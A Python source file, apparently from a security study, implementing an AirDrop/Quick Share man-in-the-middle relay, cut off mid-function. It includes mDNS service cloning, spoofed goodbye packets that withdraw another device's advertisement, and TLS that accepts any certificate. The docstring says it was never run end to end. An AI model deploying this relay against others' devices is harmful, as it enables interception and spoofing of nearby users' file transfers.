#!/usr/bin/env python3
"""airdrop_relay.py. A transparent application-layer relay between an Android
Quick Share sender and an Apple AirDrop receiver, so that each side sees the
other's genuine name and neither sees a fabricated one.

**This tool was never brought to a published result, and it cannot be run as it
stands.** Its precondition is two working AWDL data paths, each presented as an
ordinary Linux interface, one facing each device. That precondition was never
met in this study: the radio route it belongs to was judged not worth
completing, and producing those two interfaces is the hard part and is out of
scope for this file, which handles the application layer only. Nothing here
produced a number in the paper. It ships because the paper describes the
approach and a reader should be able to see the code. Read
11_radio_tooling/README.md first.

Part of the artefact package for the monitor-mode radio route against
com.google.android.mosey (Quick Share AirDrop interoperability).

Method:
    Two legs, and the process is a receiver on one and a sender on the other.

        handset  --AWDL, leg A-->  [ this process ]  --AWDL, leg B-->  Apple

    On leg A the relay is an AirDrop receiver: it advertises _airdrop._tcp over
    mDNS on the leg-A interface, terminates TLS with a fresh self-signed
    RSA-2048 certificate, and serves /Discover, /Ask and /Upload. On leg B it
    is an AirDrop sender: it opens TLS to the Apple device on port 8770,
    accepting any certificate, and re-issues each request.

    The relay is identity transparent by default, and that is the finding it
    was built to demonstrate. /Discover's ReceiverComputerName travels back
    from the real Apple device to the handset, and /Ask's SenderComputerName
    travels forward from the real handset to the Apple device. Neither user
    sees a fabricated name, and neither device is asked to trust anything it
    would not otherwise trust. --rewrite-ask and --rewrite-discover override
    individual fields, for control runs only.

    The mDNS responder is hand-rolled rather than taken from python-zeroconf,
    for three reasons: the record set has to be byte-comparable with Apple's,
    python-zeroconf does not cope with an interface holding only a scoped
    link-local address, and the goodbye primitive that --suppress-instance
    needs is not exposed.

    Two connection shapes are reproduced rather than assumed. The observed
    handset behaviour is /Discover on its own short-lived connection and /Ask
    and /Upload sharing one, and the two receivers bind the request pair by
    different rules: Apple by transfer identity, the Android receiver by source
    address and port. Reproducing the shape exactly is what stops either
    binding rule from rejecting the relay.

    Field provenance, so that it is clear which part rests on what:

        DISASSEMBLED  the /Ask request and response keys, the TLS behaviour on
                      both sides, and the binding of /Ask to /Upload by socket
                      address, address and port together.
        MEASURED      the mDNS record set, the TXT flags on each side, Apple's
                      port 8770, the Android receiver's ephemeral port, and the
                      two-connection shape.
        UNKNOWN       the HTTP verbs, the property-list encoding on the wire,
                      the outer archive framing and the x-apple-* headers.
                      Everything unknown is mirrored and never invented: the
                      client's own verb, content type and body bytes are reused
                      verbatim.

SAFETY
    This tool transmits and, in its intended configuration, puts a consent
    prompt on both devices' screens. It relays a real file between two real
    devices, so somebody must accept on the receiving side and a file then
    moves. Run it only between devices you own or hold written authorisation to
    test.

    --abort-before-upload is the contained form and the one the study intended
    to use: it relays /Discover and /Ask, so that both users see the name each
    would see, and then tears the session down before any file bytes move.
    --suppress-instance is the opposite: it sends mDNS goodbyes for another
    device's advertised instance so that the relay's clone is the only entry
    left in the sender's share sheet, which withdraws a third party's service
    from a cache that is not the operator's to edit. Use it only against your
    own devices in a room you have checked.

REQUIREMENTS
    Python 3.9 or later and the `cryptography` package, for the self-signed
    certificate. Root, for the raw multicast socket and for binding port 8770.

    Hardware: tier 4, and beyond what this package can reach. Two AWDL data
    paths presented as ordinary Linux interfaces, one per leg, which means two
    monitor-mode adapters and either the open AWDL implementation `owl` or
    awdl_bridge.py brought up twice. **This was never achieved.** There is no
    offline mode and no self-test.

    --sim-upstream stands leg B down: it synthesises the Apple side so that the
    whole of leg A can be brought up and inspected with no Apple hardware and
    no second radio. That is the only configuration this file has ever been
    exercised in.

USAGE
    sudo python3 airdrop_relay.py --ipad ADDR [options]
    sudo python3 airdrop_relay.py --sim-upstream [options]

    # leg A alone, no Apple hardware, no second radio
    sudo python3 airdrop_relay.py --sim-upstream --leg-a-iface awdl0 \\
        --abort-before-upload

    # both legs, the contained form: relay both names, move no file
    sudo python3 airdrop_relay.py --leg-a-iface awdl0a --leg-b-iface awdl0b \\
        --ipad fe80::1 --abort-before-upload

OUTPUT
    A stream of tagged lines on stderr, each stamped with seconds since
    start-up: mdns for the advertisement, legA and legB for each connection and
    request, disc and ask for the property-list contents in each direction with
    the identity keys named, NAME for the name each device will display, rewrite
    for any field overridden, and ABORT when --abort-before-upload tears the
    session down. On interruption it prints the two names actually observed,
    which is the result the tool exists to produce. Nothing is written to disk
    except the temporary certificate.
"""

from __future__ import annotations

import argparse
import asyncio
import binascii
import datetime
import ipaddress
import os
import plistlib
import random
import socket
import ssl
import struct
import sys
import tempfile
import time
import uuid

try:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID
except ImportError:  # pragma: no cover
    sys.exit("need `pip install cryptography`")

APPLE_AIRDROP_PORT = 8770
MDNS_GROUP = "ff02::fb"
MDNS_PORT = 5353

LOG_START = time.time()


def log(tag: str, msg: str) -> None:
    """Write one tagged line to stderr, stamped with seconds since start-up."""
    sys.stderr.write("[%8.3f] %-9s %s\n" % (time.time() - LOG_START, tag, msg))
    sys.stderr.flush()


# --------------------------------------------------------------------------
# 1. mDNS / DNS-SD responder for leg A
#
# We hand-roll this rather than use python-zeroconf because we need byte control
# over the record set (to mimic Apple's exactly), because zeroconf does not cope
# with a scoped link-local-only interface, and because we want the goodbye
# primitive in --suppress-instance.
# --------------------------------------------------------------------------

def enc_name(name: str) -> bytes:
    """Encode a dotted name as DNS length-prefixed labels, uncompressed."""
    out = b""
    for label in name.rstrip(".").split("."):
        b = label.encode()
        if len(b) > 63:
            raise ValueError("label too long: %r" % label)
        out += bytes([len(b)]) + b
    return out + b"\x00"


def dec_name(buf: bytes, off: int) -> tuple[str, int]:
    """Decode one DNS name, following compression pointers.

    Returns (name, offset just past the name in the original buffer). Where a
    pointer was followed, the offset returned is the one after the pointer
    rather than after the label it led to, which is what lets the caller keep
    walking the question section.
    """
    labels, jumped, orig = [], False, off
    while True:
        if off >= len(buf):
            raise ValueError("truncated name")
        n = buf[off]
        if n == 0:
            off += 1
            break
        if n & 0xC0 == 0xC0:
            ptr = struct.unpack_from("!H", buf, off)[0] & 0x3FFF
            if not jumped:
                orig = off + 2
            jumped, off = True, ptr
            continue
        labels.append(buf[off + 1:off + 1 + n].decode("utf-8", "replace"))
        off += 1 + n
    return ".".join(labels), (orig if jumped else off)


CACHE_FLUSH = 0x8000


def rr(name: str, rtype: int, rclass: int, ttl: int, rdata: bytes) -> bytes:
    """Assemble one resource record from its name, type, class, TTL and data."""
    return enc_name(name) + struct.pack("!HHI H", rtype, rclass, ttl, len(rdata)) + rdata


def txt_rdata(pairs: list[str]) -> bytes:
    """Encode TXT strings as the length-prefixed sequence a TXT record holds."""
    out = b""
    for p in pairs:
        b = p.encode()
        out += bytes([len(b)]) + b
    return out


def srv_rdata(prio: int, weight: int, port: int, target: str) -> bytes:
    """Encode SRV record data: priority, weight, port, then the target name."""
    return struct.pack("!HHH", prio, weight, port) + enc_name(target)


def ip6_arpa(addr: str) -> str:
    """Return the reverse-lookup name under ip6.arpa for one IPv6 address."""
    packed = socket.inet_pton(socket.AF_INET6, addr)
    nib = "".join("%x" % ((b >> s) & 0xF) for b in packed for s in (4, 0))
    return ".".join(reversed(nib)) + ".ip6.arpa"


class MdnsResponder:
    """Advertises one _airdrop._tcp instance on one interface, and optionally
    sends goodbyes for a competing instance."""

    def __init__(self, iface: str, addr6: str, instance: str, host: str,
                 port: int, txt: list[str], suppress: list[str],
                 announce_every: float = 2.0):
        """Record what to advertise and on which interface. Opens no socket yet.

        Args:
            iface: the leg-A interface to advertise on.
            addr6: the link-local IPv6 address published in the AAAA record.
            instance: the 12-hex-digit service instance label.
            host: the SRV target, with .local appended if it is absent.
            port: the SRV port.
            txt: the TXT strings to publish.
            suppress: instance labels to send mDNS goodbyes for.
            announce_every: seconds between announcements.
        """
        self.iface = iface
        self.ifindex = socket.if_nametoindex(iface)
        self.addr6 = addr6
        self.instance = instance
        self.host = host if host.endswith(".local") else host + ".local"
        self.port = port
        self.txt = txt
        self.suppress = suppress
        self.announce_every = announce_every
        self.sock: socket.socket | None = None
        self.fqdn = "%s._airdrop._tcp.local" % instance

    # -- record set ---------------------------------------------------------
    def _answers(self, ttl_srv: int = 120, ttl_ptr: int = 4500) -> bytes:
        """Build the full advertised record set, and return it with its count.

        Six records: the reverse pointer, the AAAA address, the service
        pointer, the SRV target and port, the TXT keys, and the service-type
        enumeration entry. The set and its TTLs mirror what an Apple device
        publishes, so that a receiver cannot separate the two by record shape.
        """
        aaaa = socket.inet_pton(socket.AF_INET6, self.addr6)
        recs = [
            rr(ip6_arpa(self.addr6), 12, 0x0001 | CACHE_FLUSH, ttl_srv, enc_name(self.host)),
            rr(self.host, 28, 0x0001 | CACHE_FLUSH, ttl_srv, aaaa),
            rr("_airdrop._tcp.local", 12, 0x0001, ttl_ptr, enc_name(self.fqdn)),
            rr(self.fqdn, 33, 0x0001 | CACHE_FLUSH, ttl_srv,
               srv_rdata(0, 0, self.port, self.host)),
            rr(self.fqdn, 16, 0x0001 | CACHE_FLUSH, ttl_ptr, txt_rdata(self.txt)),
            rr("_services._dns-sd._udp.local", 12, 0x0001, ttl_ptr,
               enc_name("_airdrop._tcp.local")),
        ]
        return b"".join(recs), len(recs)

    def _packet(self, answers: bytes, n: int, qid: int = 0) -> bytes:
        """Wrap encoded records in an mDNS response header."""
        return struct.pack("!HHHHHH", qid, 0x8400, 0, n, 0, 0) + answers

    def announce(self) -> None:
        """Send one unsolicited announcement of the advertised instance."""
        body, n = self._answers()
        self._send(self._packet(body, n))

    def goodbye_for(self, instance: str) -> None:
        """TTL-0 records for someone else's instance. This is the 'only one
        entry in the sheet' primitive: the real iPad's advertisement is
        withdrawn from the Pixel's cache so our clone is the sole match."""
        fq = "%s._airdrop._tcp.local" % instance
        recs = [
            rr("_airdrop._tcp.local", 12, 0x0001, 0, enc_name(fq)),
            rr(fq, 33, 0x0001 | CACHE_FLUSH, 0, srv_rdata(0, 0, APPLE_AIRDROP_PORT, "nonexistent.local")),
            rr(fq, 16, 0x0001 | CACHE_FLUSH, 0, txt_rdata(["flags=0"])),
        ]
        self._send(self._packet(b"".join(recs), len(recs)))

    # -- socket -------------------------------------------------------------
    def _send(self, pkt: bytes) -> None:
        """Send one packet to the mDNS group on the leg-A interface."""
        if self.sock is None:
            return
        try:
            self.sock.sendto(pkt, (MDNS_GROUP, MDNS_PORT, 0, self.ifindex))
        except OSError as e:
            log("mdns", "send failed: %s" % e)

    async def run(self) -> None:
        """Join the mDNS group, then announce continuously until cancelled.

        Sends the DNS-SD initial burst of three, then one announcement every
        --announce-every seconds together with a goodbye for each instance
        named by --suppress-instance.
        """
        s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("", MDNS_PORT))
        mreq = socket.inet_pton(socket.AF_INET6, MDNS_GROUP) + struct.pack("@I", self.ifindex)
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_JOIN_GROUP, mreq)
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_IF,
                     struct.pack("@I", self.ifindex))
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_HOPS, 255)
        s.setblocking(False)
        self.sock = s
        log("mdns", "advertising %s -> %s:%d on %s (%s) txt=%r"
            % (self.fqdn, self.host, self.port, self.iface, self.addr6, self.txt))

        loop = asyncio.get_running_loop()
        asyncio.create_task(self._answer_queries(loop, s))
        for _ in range(3):                       # DNS-SD initial burst
            self.announce()
            await asyncio.sleep(0.25)
        while True:
            self.announce()
            for inst in self.suppress:
                self.goodbye_for(inst)
            await asyncio.sleep(self.announce_every)

    async def _answer_queries(self, loop, s) -> None:
        """Answer any query for the advertised service, instance or host name.

        A malformed or unrelated packet is skipped rather than raising, because
        the multicast group carries every other responder's traffic too.
        """
        while True:
            try:
                data, src = await loop.sock_recvfrom(s, 9000)
            except (OSError, asyncio.CancelledError):
                return
            try:
                qid, flags, qd = struct.unpack_from("!HHH", data, 0)[:3]
                if flags & 0x8000:               # a response, not a query
                    continue
                off, wanted = 12, False
                for _ in range(qd):
                    name, off = dec_name(data, off)
                    qtype, _qclass = struct.unpack_from("!HH", data, off)
                    off += 4
                    n = name.lower()
                    if n in ("_airdrop._tcp.local", "_services._dns-sd._udp.local",
                             self.fqdn.lower(), self.host.lower()):
                        wanted = True
                if wanted:
                    body, cnt = self._answers()
                    self._send(self._packet(body, cnt, qid=0))
            except Exception:
                continue


# --------------------------------------------------------------------------
# 2. TLS
# --------------------------------------------------------------------------

def make_self_signed(cn: str) -> tuple[str, str]:
    """Fresh RSA-2048, self-issued, 1 year. This mirrors exactly what Mosey's own
    server does per accepted connection (Lbqy;->b, disassembled), and what an
    Apple device in Everyone mode presents. Neither peer validates it."""
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, cn)])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (x509.CertificateBuilder()
            .subject_name(name).issuer_name(name)
            .public_key(key.public_key())
            .serial_number(int.from_bytes(os.urandom(16), "big") | 1)
            .not_valid_before(now - datetime.timedelta(minutes=5))
            .not_valid_after(now + datetime.timedelta(days=365))
            .sign(key, hashes.SHA256()))
    d = tempfile.mkdtemp(prefix="adrelay-")
    cp, kp = os.path.join(d, "cert.pem"), os.path.join(d, "key.pem")
    with open(cp, "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))
    with open(kp, "wb") as f:
        f.write(key.private_bytes(serialization.Encoding.PEM,
                                  serialization.PrivateFormat.TraditionalOpenSSL,
                                  serialization.NoEncryption()))
    return cp, kp


def server_ctx(cn: str) -> ssl.SSLContext:
    """TLS context for leg A, matching what the Android receiver's server does.

    TLS 1.3 minimum, a fresh self-signed certificate, and no client
    certificate requested, because the receiver never sets needClientAuth
    either. HTTP/1.1 is forced through ALPN to keep the sender off HTTP/2.
    """
    cp, kp = make_self_signed(cn)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_3
    ctx.load_cert_chain(cp, kp)
    ctx.verify_mode = ssl.CERT_NONE          # Mosey never sets needClientAuth
    try:
        ctx.set_alpn_protocols(["http/1.1"])  # force the Pixel off h2
    except NotImplementedError:
        pass
    return ctx


def client_ctx() -> ssl.SSLContext:
    """Mosey's outgoing side: TrustManager with an empty checkServerTrusted and a
    HostnameVerifier returning true. We reproduce it, which is also what makes
    the iPad leg possible: Everyone mode does not verify us either."""
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_3
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_alpn_protocols(["http/1.1"])
    except NotImplementedError:
        pass
    return ctx


# --------------------------------------------------------------------------
# 3. Minimal HTTP/1.1
# --------------------------------------------------------------------------

class Http:
    """Just enough HTTP/1.1 to relay these three requests without reframing."""

    @staticmethod
    async def read_head(r: asyncio.StreamReader) -> tuple[str, str, dict[str, str], list[str]]:
        """Read a request line and its headers.

        Returns (method, path, headers lowercased by name, header order as
        received). The order is kept because it is one of the things that
        distinguishes one client from another.
        """
        line = await r.readuntil(b"\r\n")
        parts = line.decode("latin-1").rstrip().split(" ")
        if len(parts) < 2:
            raise ValueError("bad request line %r" % line)
        method, path = parts[0], parts[1]
        headers: dict[str, str] = {}
        order: list[str] = []
        while True:
            h = await r.readuntil(b"\r\n")
            if h in (b"\r\n", b"\n", b""):
                break
            k, _, v = h.decode("latin-1").rstrip().partition(":")
            headers[k.strip().lower()] = v.strip()
            order.append(k.strip())
        return method, path, headers, order

    @staticmethod
    async def read_status(r: asyncio.StreamReader) -> tuple[int, str, dict[str, str]]:
        """Read a status line and its headers, returning (code, reason, headers)."""
        line = await r.readuntil(b"\r\n")
        parts = line.decode("latin-1").rstrip().split(" ", 2)
        code = int(parts[1]) if len(parts) > 1 else 500
        reason = parts[2] if len(parts) > 2 else ""
        headers = {}
        while True:
            h = await r.readuntil(b"\r\n")
            if h in (b"\r\n", b"\n", b""):
                break
            k, _, v = h.decode("latin-1").rstrip().partition(":")
            headers[k.strip().lower()] = v.strip()
        return code, reason, headers

    @staticmethod
    async def read_body(r: asyncio.StreamReader, headers: dict[str, str],
                        limit: int = 8 << 20) -> bytes:
        """Read one whole body into memory, chunked or content-length framed.

        Used for the small property-list bodies. /Upload is streamed by
        pipe_body instead, because its body is the file.
        """
        if headers.get("transfer-encoding", "").lower() == "chunked":
            out = b""
            while True:
                size_line = await r.readuntil(b"\r\n")
                n = int(size_line.strip().split(b";")[0], 16)
                if n == 0:
                    await r.readuntil(b"\r\n")
                    break
                out += await r.readexactly(n)
                await r.readexactly(2)
                if len(out) > limit:
                    raise ValueError("body over limit")
            return out
        n = int(headers.get("content-length", "0") or 0)
        return await r.readexactly(n) if n else b""

    @staticmethod
    async def pipe_body(r: asyncio.StreamReader, w: asyncio.StreamWriter,
                        headers: dict[str, str], chunk: int = 65536) -> int:
        """Stream a body through without buffering. Preserves chunked framing."""
        total = 0
        if headers.get("transfer-encoding", "").lower() == "chunked":
            while True:
                size_line = await r.readuntil(b"\r\n")
                w.write(size_line)
                n = int(size_line.strip().split(b";")[0], 16)
                if n == 0:
                    trailer = await r.readuntil(b"\r\n")
                    w.write(trailer)
                    await w.drain()
                    return total
                left = n
                while left:
                    d = await r.read(min(chunk, left))
                    if not d:
                        raise ConnectionError("eof mid-chunk")
                    w.write(d)
                    left -= len(d)
                    total += len(d)
                    await w.drain()
                w.write(await r.readexactly(2))
        else:
            left = int(headers.get("content-length", "0") or 0)
            while left:
                d = await r.read(min(chunk, left))
                if not d:
                    raise ConnectionError("eof mid-body")
                w.write(d)
                left -= len(d)
                total += len(d)
                await w.drain()
        return total


HOP_BY_HOP = {"connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
              "te", "trailers", "transfer-encoding", "upgrade", "host"}


def forwardable(headers: dict[str, str]) -> dict[str, str]:
    """Drop the hop-by-hop headers, which must not be relayed to the far side."""
    return {k: v for k, v in headers.items() if k not in HOP_BY_HOP}


def render_headers(h: dict[str, str]) -> bytes:
    """Render a header mapping as the wire form, one CRLF-terminated line each."""
    return b"".join(("%s: %s\r\n" % (k, v)).encode("latin-1") for k, v in h.items())


# --------------------------------------------------------------------------
# 4. Plists
# --------------------------------------------------------------------------

def parse_plist(b: bytes):
    """Parse a property list, or return None and log when it will not parse.

    Returning None is deliberate: the caller then relays the body verbatim
    rather than re-encoding it, so an encoding this relay does not understand
    still reaches the far side unaltered.
    """
    if not b:
        return None
    try:
        return plistlib.loads(b)
    except Exception as e:
        log("plist", "parse failed (%s), passing through %d bytes verbatim" % (e, len(b)))
        return None


def dump_plist(obj, like: bytes) -> bytes:
    """Re-encode a property list in the same format the original arrived in."""
    fmt = plistlib.FMT_BINARY if like[:8] == b"bplist00" else plistlib.FMT_XML
    return plistlib.dumps(obj, fmt=fmt)


IDENTITY_KEYS = ("SenderComputerName", "SenderModelName", "SenderID", "BundleID",
                 "ReceiverComputerName", "ReceiverModelName", "Manufacturer", "Model")


def describe(obj) -> str:
    """Summarise a property list for the log: the identity keys, then the rest.

    Only the identity keys are printed in full. Everything else is named but
    not shown, which keeps the log readable and avoids printing body content.
    """
    if not isinstance(obj, dict):
        return "<%s>" % type(obj).__name__
    seen = {k: obj[k] for k in IDENTITY_KEYS if k in obj}
    extra = [k for k in obj if k not in IDENTITY_KEYS]
    return "%r  +keys=%r" % (seen, extra)


def apply_rewrites(obj, rewrites: dict[str, str], tag: str):
    """Override the named keys of a property list, logging each change.

    Returns (object, whether anything changed). No rewrite is the default and
    is the attack; this exists for control runs.
    """
    if not isinstance(obj, dict) or not rewrites:
        return obj, False
    changed = False
    for k, v in rewrites.items():
        if k in obj or True:
            if obj.get(k) != v:
                log("rewrite", "%s: %s %r -> %r" % (tag, k, obj.get(k), v))
            obj[k] = v
            changed = True
    return obj, changed


# --------------------------------------------------------------------------
# 5. Upstream (leg B): we are the AirDrop sender to the iPad
# --------------------------------------------------------------------------

class Upstream:
    """One TLS connection to [iPad]:8770.

    Apple binds /Ask to /Upload by TransferID, and Mosey binds by source
    address+port; the observed Pixel behaviour is /Discover on its own
    short-lived connection and /Ask+/Upload sharing one. We reproduce that
    shape exactly so that neither binding rule can reject us."""

    def __init__(self, host: str, port: int, iface: str | None, ctx: ssl.SSLContext):
        """Record where the far side is and how to reach it. Opens nothing yet."""
        self.host, self.port, self.iface, self.ctx = host, port, iface, ctx
        self.r: asyncio.StreamReader | None = None
        self.w: asyncio.StreamWriter | None = None

    async def connect(self) -> None:
        """Open one TLS connection to the far side, scoping a link-local address.

        A link-local address without an interface scope is ambiguous, and the
        connection would be attempted on whichever interface the routing table
        prefers rather than on leg B.
        """
        host = self.host
        if host.startswith("fe80:") and self.iface and "%" not in host:
            host = "%s%%%s" % (host, self.iface)
        self.r, self.w = await asyncio.open_connection(host, self.port, ssl=self.ctx,
                                                       server_hostname=None)
        ssl_obj = self.w.get_extra_info("ssl_object")
        log("legB", "TLS up to [%s]:%d  version=%s cipher=%s alpn=%r"
            % (host, self.port, ssl_obj.version(), ssl_obj.cipher()[0],
               ssl_obj.selected_alpn_protocol()))

    async def request(self, method: str, path: str, headers: dict[str, str],
                      body: bytes) -> tuple[int, dict[str, str], bytes]:
        """Send one request with a buffered body and read the whole reply."""
        h = dict(headers)
        h["content-length"] = str(len(body))
        self.w.write(("%s %s HTTP/1.1\r\n" % (method, path)).encode("latin-1"))
        self.w.write(render_headers(h) + b"\r\n")
        if body:
            self.w.write(body)
        await self.w.drain()
        code, _reason, rh = await Http.read_status(self.r)
        rb = await Http.read_body(self.r, rh)
        return code, rh, rb

    async def stream_request(self, method: str, path: str, headers: dict[str, str],
                             src: asyncio.StreamReader,
                             src_headers: dict[str, str]) -> tuple[int, dict[str, str], bytes]:
        """Used for /Upload: forward the DVZip/CPIO body without buffering it.
        We never parse it; the bytes the iPad receives are the bytes the Pixel
        sent, which is what makes the file arrive intact."""
        h = dict(headers)
        if src_headers.get("transfer-encoding", "").lower() == "chunked":
            h["transfer-encoding"] = "chunked"
            h.pop("content-length", None)
        else:
            h["content-length"] = src_headers.get("content-length", "0")
        self.w.write(("%s %s HTTP/1.1\r\n" % (method, path)).encode("latin-1"))
        self.w.write(render_headers(h) + b"\r\n")
        await self.w.drain()
        t0 = time.time()
        n = await Http.pipe_body(src, self.w, src_headers)
        log("legB", "/Upload streamed %d bytes in %.2fs" % (n, time.time() - t0))
        code, _reason, rh = await Http.read_status(self.r)
        rb = await Http.read_body(self.r, rh)
        return code, rh, rb

    async def close(self) -> None:
        """Close the connection, ignoring an error from a socket already gone."""
        if self.w is not None:
            try:
                self.w.close()
                await self.w.wait_closed()
            except Exception:
                pass
            self.r = self.w = None


class FakeUpstream(Upstream):
    """--sim-upstream: stands in for the iPad so the whole leg-A path and the
    proxy logic can be exercised with no Apple hardware and no second radio.
    This is what the cut-down experiment runs against while you bring up the
    radio side."""

    def __init__(self, name: str, model: str):
        """Record the receiver name and model the simulated far side reports."""
        self.name, self.model = name, model

    async def connect(self):
        """Log the simulated identity. Opens no socket, because there is none."""
        log("legB", "SIMULATED upstream: ReceiverComputerName=%r ReceiverModelName=%r"
            % (self.name, self.model))

    async def request(self, method, path, headers, body):
        """Answer /Discover and /Ask with the simulated identity, 200 otherwise."""
        if path.startswith("/Discover"):
            pl = {"ReceiverComputerName": self.name, "ReceiverModelName": self.model}
            return 200, {"content-type": "application/octet-stream"}, plistlib.dumps(pl, fmt=plistlib.FMT_BINARY)
        if path.startswith("/Ask"):
            pl = {"ReceiverComputerName": self.name, "ReceiverModelName": self.model}
            return 200, {"content-type": "application/octet-stream"}, plistlib.dumps(pl, fmt=plistlib.FMT_BINARY)
        return 200, {}, b""

    async def stream_request(self, method, path, headers, src, src_headers):
        """Consume and discard the uploaded body, reporting how much arrived.

        The body has to be drained rather than ignored, or the sender blocks
        and the measurement becomes one of this relay's own back pressure.
        """
        n = 0
        if src_headers.get("transfer-encoding", "").lower() == "chunked":
            while True:
                sl = await src.readuntil(b"\r\n")
                k = int(sl.strip().split(b";")[0], 16)
                if k == 0:
                    await src.readuntil(b"\r\n")
                    break
                await src.readexactly(k)
                await src.readexactly(2)
                n += k
        else:
            left = int(src_headers.get("content-length", "0") or 0)
            while left:
                d = await src.read(min(65536, left))
                if not d:
                    break
                left -= len(d)
                n += len(d)
        log("legB", "SIMULATED /Upload sank %d bytes" % n)
        return 200, {}, b""

    async def close(self):
        """Nothing to close: the simulated far side holds no socket."""
        pass


# --------------------------------------------------------------------------
# 6. Downstream (leg A): we are the AirDrop receiver to the Pixel
# --------------------------------------------------------------------------

class Relay:
    """The leg-A server, and one upstream session per relayed connection.

    Sessions are keyed by the leg-A connection object rather than by transfer
    identity, which is what reproduces the receiver's own binding rule: /Upload
    is accepted only on the connection whose /Ask opened the session.
    """

    def __init__(self, args):
        """Build the client TLS context and parse the rewrite tables."""
        self.args = args
        self.cctx = client_ctx()
        self.sessions: dict[object, Upstream] = {}
        self.saw_receiver_name: str | None = None
        self.saw_sender_name: str | None = None
        self.rw_ask = dict(kv.split("=", 1) for kv in args.rewrite_ask)
        self.rw_disc = dict(kv.split("=", 1) for kv in args.rewrite_discover)

    def new_upstream(self) -> Upstream:
        """Return a real upstream, or the simulated one under --sim-upstream."""
        if self.args.sim_upstream:
            return FakeUpstream(self.args.sim_name, self.args.sim_model)
        return Upstream(self.args.ipad, self.args.ipad_port, self.args.leg_b_iface, self.cctx)

    async def handle(self, r: asyncio.StreamReader, w: asyncio.StreamWriter) -> None:
        """Serve one leg-A connection, dispatching each request in turn.

        The connection object identifies the session, so /Upload can be bound
        to the /Ask that preceded it on the same connection. The session's
        upstream is closed when the connection ends, however it ends.
        """
        peer = w.get_extra_info("peername")
        conn_key = object()
        log("legA", "connection from %r" % (peer,))
        try:
            while True:
                try:
                    method, path, headers, _order = await Http.read_head(r)
                except (asyncio.IncompleteReadError, ConnectionResetError, ValueError):
                    break
                log("legA", "%s %s  ct=%r te=%r cl=%r tid=%r"
                    % (method, path, headers.get("content-type"),
                       headers.get("transfer-encoding"), headers.get("content-length"),
                       headers.get("transferid")))
                base = path.split("?")[0].rstrip("/")
                if base.startswith("/Discover"):
                    await self.do_discover(method, path, headers, r, w)
                elif base.startswith("/Ask"):
                    await self.do_ask(method, path, headers, r, w, conn_key)
                elif base.startswith("/Upload"):
                    await self.do_upload(method, path, headers, r, w, conn_key)
                    break
                else:
                    await Http.read_body(r, headers)
                    await self.reply(w, 404, {}, b"")
                if headers.get("connection", "").lower() == "close":
                    break
        except Exception as e:
            log("legA", "handler error: %r" % (e,))
        finally:
            up = self.sessions.pop(conn_key, None)
            if up is not None:
                await up.close()
            try:
                w.close()
            except Exception:
                pass

    async def reply(self, w: asyncio.StreamWriter, code: int,
                    headers: dict[str, str], body: bytes) -> None:
        """Write one response to leg A, framed by content length.

        The far side's own framing headers are dropped and replaced, because
        the body relayed back has already been buffered here.
        """
        h = dict(headers)
        h.pop("transfer-encoding", None)
        h.pop("content-length", None)
        h["Content-Length"] = str(len(body))
        w.write(("HTTP/1.1 %d %s\r\n" % (code, {200: "OK", 400: "Bad Request",
                                                404: "Not Found",
                                                500: "Internal Server Error"}.get(code, "OK"))
                 ).encode("latin-1"))
        w.write(render_headers(h) + b"\r\n")
        if body:
            w.write(body)
        await w.drain()

    # -- /Discover ----------------------------------------------------------
    async def do_discover(self, method, path, headers, r, w) -> None:
        """The Pixel asks who we are. We ask the real iPad who *it* is and hand
        the answer back unaltered. This is the whole attack in four lines: the
        name in the Pixel's share sheet is the iPad's genuine name, emitted by
        the iPad, seconds ago."""
        body = await Http.read_body(r, headers)
        obj = parse_plist(body)
        log("disc>", "from Pixel: %s" % describe(obj))
        up = self.new_upstream()
        try:
            await up.connect()
            code, rh, rb = await up.request(method, path, forwardable(headers), body)
        except Exception as e:
            log("legB", "/Discover upstream failed: %r" % (e,))
            await self.reply(w, 500, {}, b"")
            return
        finally:
            await up.close()
        robj = parse_plist(rb)
        log("disc<", "from iPad (%d): %s" % (code, describe(robj)))
        if isinstance(robj, dict):
            if "ReceiverComputerName" in robj:
                self.saw_receiver_name = robj["ReceiverComputerName"]
                log("NAME", "Pixel will display: %r" % self.saw_receiver_name)
            robj, ch = apply_rewrites(robj, self.rw_disc, "/Discover response")
            if ch:
                rb = dump_plist(robj, rb)
        await self.reply(w, code, forwardable(rh), rb)

    # -- /Ask ---------------------------------------------------------------
    async def do_ask(self, method, path, headers, r, w, conn_key) -> None:
        """The Pixel asks for consent. We open the connection to the iPad that
        will also carry /Upload, forward the Pixel's own SenderComputerName and
        SenderModelName untouched, and block here until the iPad's user taps
        Accept. The iPad's consent prompt therefore names the real Pixel."""
        body = await Http.read_body(r, headers)
        obj = parse_plist(body)
        log("ask >", "from Pixel: %s" % describe(obj))
        if isinstance(obj, dict) and "SenderComputerName" in obj:
            self.saw_sender_name = obj["SenderComputerName"]
            log("NAME", "iPad will display: %r  (model %r)"
                % (self.saw_sender_name, obj.get("SenderModelName")))
        out = body
        if isinstance(obj, dict):
            obj, ch = apply_rewrites(obj, self.rw_ask, "/Ask request")
            if ch:
                out = dump_plist(obj, body)

        up = self.new_upstream()
        try:
            await up.connect()
        except Exception as e:
            log("legB", "/Ask connect failed: %r" % (e,))
            await self.reply(w, 500, {}, b"")
            return
        self.sessions[conn_key] = up
        try:
            log("legB", "forwarding /Ask; waiting on the iPad user to accept "
                        "(no timeout imposed by us)")
            code, rh, rb = await up.request(method, path, forwardable(headers), out)
        except Exception as e:
